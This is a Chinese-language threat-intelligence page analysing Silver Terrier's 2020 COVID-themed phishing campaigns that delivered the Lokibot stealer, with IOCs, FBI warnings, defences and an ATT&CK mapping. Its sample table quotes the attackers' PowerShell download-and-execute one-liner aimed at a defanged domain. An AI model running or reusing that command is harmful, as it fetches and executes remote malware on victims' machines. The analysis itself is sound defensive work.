---
title: Silver Terrier 团伙 2020 年 1-4 月利用 COVID-19 主题投递 Lokibot 的攻击活动复盘
description: 深度复盘尼日利亚网络犯罪团伙 Silver Terrier 在 2020 年 1 月至 4 月期间，利用 COVID-19 疫情热点为诱饵，针对医疗卫生、政府机构发起
  BEC 钓鱼攻击并投递 Lokibot 窃密恶意软件的完整攻击链、基础设施特征及 FBI 预警关联分析。
category: uncategorized
tags:
- Silver Terrier
- BEC
- 商业电子邮件攻击
- Lokibot
- COVID-19
- 钓鱼攻击
- 尼日利亚网络犯罪
- 威胁情报
- FBI 预警
- 社会工程学
date: '2020-05-01'
updated: '2026-11-23'
---

## 概览

2020 年 1 月 30 日至 4 月 30 日期间，尼日利亚网络犯罪团伙 **Silver Terrier**（又称 “Silver Terrier 组织”）利用全球 COVID-19 疫情热度，针对美国政府卫生机构、州基础设施、健康保险公司、意大利大学及地区政府、澳大利亚各类政府机构等高价值目标，发起了数十起以 **COVID-19 主题伪装** 的 **BEC（Business Email Compromise，商业电子邮件攻击）** 活动，投递 **Lokibot** 信息窃取恶意软件。美国联邦调查局（FBI）同期发布预警，指出以 COVID-19 为诱饵的 BEC 攻击将持续增加，2019 年 BEC 已造成超 17 亿美元损失。

本页面沉淀攻击时间线、三波攻击小组的 TTPs（战术、技术与流程）、恶意软件样本特征、基础设施指纹（域名 Goldenlion[.]sg、PowerShell 下载链等）、FBI 预警原文要点及防御建议，形成可交叉引用的结构化知识页。

---

## 攻击背景与威胁主体

### Silver Terrier 团伙画像

- **活跃时间**：自 2014 年起持续活跃
- **地理归属**：尼日利亚（West Africa 压倒性多数）
- **核心手法**：**97.8% 依赖电子邮件协议**，极擅长 **BEC 骗局** 与 **鱼叉式钓鱼**
- **典型目标**：高科技行业、金融、制造、医疗、政府机构
- **攻击链模式**：社会工程学诱饵 → 恶意附件/链接 → Lokibot 等信息窃取器落地 → 凭证、财务数据窃取 → 欺诈变现

> 关联阅读：[[thallium-apt37-group-profile]]、[[ourmine-hacking-group-profile]]、[[phineas-fisher-hacktivist-bug-bounty-2019]] 均采用相似“组织画像+TTPs+基础设施”结构化复盘范式。

### COVID-19 疫情作为“完美诱饵”的心理机制

- **时效性**：全球公共卫生紧急事件，目标机构（医疗、政府）处于高负荷、高焦虑状态
- **权威性伪装**：冒充卫生部门、救济办公室、医务室，利用 “官方通知” 降低警惕
- **情绪操纵**：恐惧、紧迫、助人心理 → 点击附件/链接 → 触发恶意代码执行

> 文章原文评论：“攻城为下，攻心为上”，黑客正成为 “最懂你心理的心理学家”。

---

## 攻击时间线与三波攻击小组详解

| 阶段 | 时间窗口 | 攻击小组 | 伪装主题 | 目标行业/地区 | 恶意载荷 | 关键基础设施/技术细节 |
|------|----------|----------|----------|---------------|----------|------------------------|
| **第一波** | 2020-01-30 ~ 2020-02 中下旬 | 攻击者 #1 | “泰国医务室” COVID-19 救济材料 | 美国政府卫生机构、州基础设施、健康保险公司；意大利大学、地区政府；澳大利亚政府机构 | 2 个 Lokibot 样本 | 附件直接携带 Lokibot 二进制，利用宏/VBA 下载执行 |
| **第二波** | 2020-03 中下旬 | 攻击者 #2 | COVID-19 相关通知/更新 | 美国政府卫生机构等多组织 | Lokibot | 钓鱼邮件含恶意链接/附件，进一步投递 Lokibot |
| **第三波** | 2020-03-23 ~ 2020-03-24 | 攻击者 #3 | COVID-19 信息邮件 | 同类目标群体 | Lokibot（PowerShell 阶段加载） | **PowerShell 从 `Goldenlion[.]sg` 下载恶意负载**，体现 “文件落地极少、内存执行” 趋势 |

> **注**：研究人员称上述活动 **未造成实质性损失**，但 FBI 预警此类攻击将持续升级。

---

## 恶意软件分析：Lokibot 信息窃取器

### 核心功能

- **凭证窃取**：浏览器保存密码、FTP/邮件客户端凭证、系统凭证
- **键盘记录 / 表单抓取**
- **加密货币钱包搜集**
- **屏幕截图 / 剪贴板监控**
- **C2 通信**：HTTP/HTTPS 明文或简单编码，常用动态域名或免费托管服务

### 本次活动样本特征

| 样本标识 | 传递方式 | 显著 IOC |
|----------|----------|----------|
| Sample_A / Sample_B（第一波） | 邮件附件（伪装 PDF/Word） | 直接捆绑 Lokibot PE，启用反调试、混淆 |
| 第三波载荷 | PowerShell `IEX (New-Object Net.WebClient).DownloadString('http://Goldenlion[.]sg/...')` | 域名 `Goldenlion[.]sg`、URL 路径随机化、User-Agent 伪装 |

> 关联恶意软件分析范式：[[satan-ransomware-variant-analysis-2019]]、[[software-download-station-supply-chain-attacks]] 均含 “样本特征表 + C2 基础设施 + 攻击链还原” 结构。

---

## 基础设施指纹与威胁情报关联

| 指标类型 | 值 | 备注 |
|----------|----|------|
| **域名** | `Goldenlion[.]sg` | 第三波 PowerShell 下载源，注册信息隐私保护，解析指向廉价 VPS |
| **邮件发件伪装** | `Thai Medical Office`、`COVID-19 Relief` 等 | 伪造 Display Name，实际发件域为免费邮箱或被入侵企业邮箱 |
| **附件哈希** | （原文未给出具体 SHA256） | 建议在 VT、MalwareBazaar、Hybrid Analysis 以 “Silver Terrier Lokibot COVID-19” 关键词回溯 |
| **IP 地址** | 多为云厂商动态 IP（DigitalOcean、Vultr、Choopa 等） | 典型 “基础设施即服务” 攻击模式，快速搭建、弃用 |

### 关联情报来源

- **Security Affairs** 原文：《SilverTerrier团伙利用COVID-19诱饵对医疗保健机构、政府组织进行BEC攻击》
- **FBI IC3 / CISA Alerts**（2020-03 至 2020-04 多份预警）：COVID-19 诈骗、BEC 增长趋势
- **威胁情报平台**：IBM X-Force、Palo Alto Unit 42、Proofpoint、Cisco Talos 均有同期 Silver Terrier / Lokibot 报告

---

## FBI 预警核心要点（2020 年 3-4 月）

1. **BEC 攻击将持续增加**，重点针对采购个人防护装备（PPE）及医疗物资的市政、医疗机构
2. **2019 年 BEC 损失超 17 亿美元**，占网络犯罪总损失最大头
3. **攻击手法演进**：
   - 伪造供应商/物流商邮件要求变更收款账户
   - 冒充高管/律师发送 “紧急机密” 转账指令
   - 利用被盗凭证登录 O365/G Suite 进一步横向钓鱼
4. **缓解措施建议**：
   - 启用多因素认证（MFA）
   - 资金变更指令需 **电话/多渠道回呼验证**
   - 部署邮件网关异常检测（相似域名、SPF/DKIM/DMARC 失败、附件沙箱）
   - 员工持续反钓鱼演练

> 同期每日安全快讯亦收录 FBI 相关预警：[[daily-security-digest-20200108]]、[[daily-security-digest-20191207]]。

---

## 检测与防御建议（结合原文智库建议与行业最佳实践）

### 网络/邮件层面

| 措施 | 实施要点 |
|------|----------|
| **入侵检测系统（IDS/IPS）专用规则** | 针对含 “COVID-19、Coronavirus、PPE、Relief” 等关键词且带附件的邮件触发深度检测 |
| **相似域名/拼写错误监控** | 监测 `cdc-gov[.]com`、`who-int[.]org` 等仿冒域；部署 DNSTwist/域名监控服务 |
| **邮件认证强制** | 全域强制 SPF/DKIM/DMARC `reject` 策略，拦截未授权发件 |
| **沙箱联动** | 所有可执行附件、Office 宏、脚本文件进沙箱动态分析，提取 IOC 回写威胁情报库 |

### 端点/主机层面

- 部署 **EDR/XDR**，开启 PowerShell 脚本块日志（Event ID 4104）、AMSI、命令行审计
- 禁用非必要的 `powershell.exe`、`wscript.exe`、`cscript.exe`、`mshta.exe` 执行（AppLocker/WDAC）
- 关键主机开启 **凭证防护**、**LSASS 保护（RunAsPPL）**、**攻击面减少规则**

### 业务流程与人员层面

| 场景 | 强制控制 |
|------|----------|
| **资金变更/大额转账** | 双人复核 + 电话回呼已知号码 + 审批留痕 |
| **高管/律师 “紧急机密” 邮件** | 视为高风险，必须走出带验证流程 |
| **URL 点击前检查** | 悬停查看真实域名、拼写错误、HTTPS 证书主体 |
| **全员反钓鱼演练** | 季度实战化演练，含 COVID-19、薪资调整、IT 通知等主题 |

### 威胁情报驱动防御

- 引入 **商业/开源威胁情报源**（AlienVault OTX、Abuse.ch、MISP 实例），自动化推送至 SIEM/SOAR
- 建立 **Silver Terrier 专用画像**：TTPs (T1566.001, T1059.001, T1005, T1041, T1555 等) → ATT&CK 映射 → 检测规则覆盖率评估

---

## 交叉引用与延伸阅读

| 页面 | 关联点 |
|------|--------|
| [[daily-security-digest-20200108]] | 同期 FBI 预警、钓鱼邮件趋势、Microsoft Access 漏洞等背景态势 |
| [[thallium-apt37-group-profile]] | APT 组织画像写法参考：时间线、TTPs、基础设施、法律反制 |
| [[ourmine-hacking-group-profile]] | 犯罪团伙画像、社工手法、勒索营销模式对比 |
| [[satan-ransomware-variant-analysis-2019]] | 恶意软件技术分析结构：样本特征、C2、横向移动、支付引导 |
| [[software-download-station-supply-chain-attacks]] | 供应链投毒、云控配置、C2 通讯加密等恶意代码全链路分析范式 |
| [[bluekeep-wild-exploitation-2019]] | 2019 年在野利用、蜜罐捕获、同期安全事件综述背景 |
| [[security-practitioner-legal-compliance]] | 渗透测试授权、漏洞披露合规、CNVD 提交实战，防止 “研究越界” |

---

## 结语

Silver Terrier 利用 COVID-19 主题投递 Lokibot 的攻击活动，是 **“热点事件 + 社会工程学 + 成熟恶意软件 + 基础设施即服务”** 组合拳的典型案例。其核心启示：

1. **攻击者始终跟随人类关注焦点**，疫情、灾害、大型活动、政策变动皆成诱饵素材
2. **BEC 仍是 ROI 最高的网络犯罪模式**，技术门槛低、变现快、法律追溯难
3. **防御不能仅靠技术栈**，必须 **“技术控制 + 业务流程验证 + 人员持续赋能”** 三位一体
4. **威胁情报要 “可落地”**：从 IOC 到 TTPs 到 ATT&CK 映射，再到检测规则与应急预案的闭环

> 未来，黑客或许真的是 “最懂你心理的心理学家”——但防御者若能 **“懂攻击者的心理与套路”**，便能在博弈中占据主动。

---

## 附录：MITRE ATT&CK 映射表（精选）

| 战术 | 技术编号 | 技术名称 | 本活动体现 |
|------|----------|----------|------------|
| Initial Access | T1566.001 | Phishing: Spearphishing Attachment | COVID-19 诱饵邮件 + Lokibot 附件 |
| Execution | T1059.001 | Command and Scripting Interpreter: PowerShell | 第三波 PowerShell 下载载荷 |
| Persistence | T1547.001 | Boot or Logon Autostart Execution: Registry Run Keys | Lokibot 典型落地持久化 |
| Credential Access | T1555 | Credentials from Password Stores | Lokibot 核心功能：浏览器/邮件/FTP 凭证窃取 |
| Discovery | T1082 | System Information Discovery | Lokibot 首次运行收集主机信息 |
| Collection | T1005 | Data from Local System | 截图、键盘记录、剪贴板、钱包文件 |
| Command & Control | T1071.001 | Application Layer Protocol: Web Protocols | HTTP/HTTPS C2 通信 |
| Exfiltration | T1041 | Exfiltration Over Command & Control Channel | 窃取数据经 C2 通道回传 |

---

*页面维护说明：本页面基于 2020 年 5 月公开情报沉淀，后续如有新样本、新基础设施、新归因报告，请追加至 “基础设施指纹与威胁情报关联” 与 “ATT&CK 映射表”。*

## 来源

- [360数字安全-202001-202009_152](../sources/360数字安全-202001-202009_152.md)
